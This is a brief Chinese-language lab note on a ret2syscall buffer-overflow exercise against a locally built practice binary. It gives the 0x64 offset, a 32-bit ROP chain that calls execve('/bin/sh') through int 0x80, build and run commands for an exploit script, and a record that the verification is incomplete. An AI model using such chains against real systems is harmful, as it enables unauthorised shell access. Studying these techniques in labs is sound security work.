# ret2syscall 验证记录

## 偏移

`char s[0x60]` 到返回地址的偏移为 `0x64`。

## 32 位 payload

```text
padding
+ pop eax; ret
+ 11
+ pop ebx; ret
+ /bin/sh 地址
+ pop ecx; ret
+ 0
+ pop edx; ret
+ 0
+ int 0x80
```

脚本会自动从 ELF 搜索 gadget 和 `/bin/sh` 字符串。

## 已验证

- Python 语法和 CLI 通过。
- 本机 64 位验证目标已生成，但不含 `pop rax`、`pop rbx`、`pop rcx`、`pop rdx`、`syscall` gadget，因此不能用于动态 syscall 验证。
- 32 位正式目标需要 `pop eax/ebx/ecx/edx` 和 `int 0x80`，当前宿主机缺少 multilib，未生成正式 ELF。

## 正式复现

```bash
make -C src/ret2syscall clean all
.venv/bin/python src/ret2syscall/exploit.py src/ret2syscall/target
```

最终报告使用正式 32 位目标的 shell 输出。